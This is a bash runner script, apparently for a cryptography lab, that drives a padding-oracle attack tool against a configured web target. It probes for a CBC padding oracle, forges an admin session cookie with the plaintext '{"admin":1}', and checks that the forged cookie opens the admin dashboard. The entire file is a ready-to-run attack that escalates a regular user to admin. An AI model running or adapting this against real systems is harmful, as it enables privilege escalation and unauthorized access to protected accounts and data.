#!/bin/bash
# ModeCrypt CBC demo runner (authorized target only).
#
# Usage:
#   ./run_cbc.sh          # probe + forge + verify
#   ./run_cbc.sh probe    # only check for the padding oracle
#   ./run_cbc.sh forge    # only forge the admin token and verify it
#
# Everything you normally need to change lives in the block below.

set -euo pipefail
cd "$(dirname "$0")"

# ---------------------------------------------------------------------------
# Target settings
# ---------------------------------------------------------------------------
TARGET="https://shadsyn.tech/cbc-lab"
ORACLE_FILE="oracle.json"

# A token that the target already accepts as "valid padding". It is only used
# for the probe step; forging does not need a real session. When SAMPLE_URL is
# set the token is fetched automatically; set SAMPLE_URL="" and fill
# SAMPLE_TOKEN to use a fixed token (for example with oracle-external.json).
SAMPLE_URL="https://shadsyn.tech/cbc-lab/sample"
SAMPLE_TOKEN=""

# The plaintext we want the application to decrypt.
PAYLOAD='{"admin":1}'

# How the forged token is delivered and verified.
COOKIE_NAME="vault_session"
VERIFY_URL="$TARGET/dashboard"
VERIFY_MARKER="Admin Vault"

# Output and tuning.
REPORT_FILE="cbc-attack-report.json"
WORKERS="${WORKERS:-8}"
PYTHON="${PYTHON:-python3}"
# ---------------------------------------------------------------------------

export PYTHONPATH="${PYTHONPATH:-src}"

step="${1:-all}"

run_probe() {
  echo "== Step 1: is there a padding oracle? =="
  local token="$SAMPLE_TOKEN"
  if [ -n "$SAMPLE_URL" ]; then
    if ! token=$("$PYTHON" - "$SAMPLE_URL" <<'PY'
import json, sys, urllib.request
with urllib.request.urlopen(sys.argv[1], timeout=15) as response:
    print(json.load(response)["token"])
PY
); then
      echo "Could not fetch a sample token from $SAMPLE_URL" >&2
      exit 1
    fi
  fi
  "$PYTHON" -m modecrypt.main cbc probe "$ORACLE_FILE" \
    --token "$token" \
    --token-encoding hex \
    --authorized
}

run_forge() {
  echo "== Step 2: forge the admin token and verify it =="
  "$PYTHON" -m modecrypt.main cbc forge "$ORACLE_FILE" \
    --payload "$PAYLOAD" \
    --workers "$WORKERS" \
    --website "$TARGET" \
    --objective "Regular user performs the admin-only vault action" \
    --verify-url "$VERIFY_URL" \
    --cookie-name "$COOKIE_NAME" \
    --verify-marker "$VERIFY_MARKER" \
    --report "$REPORT_FILE" \
    --authorized
}

case "$step" in
  probe) run_probe ;;
  forge) run_forge ;;
  all)
    run_probe
    echo
    run_forge
    ;;
  *)
    echo "usage: $0 [probe|forge|all]" >&2
    exit 2
    ;;
esac
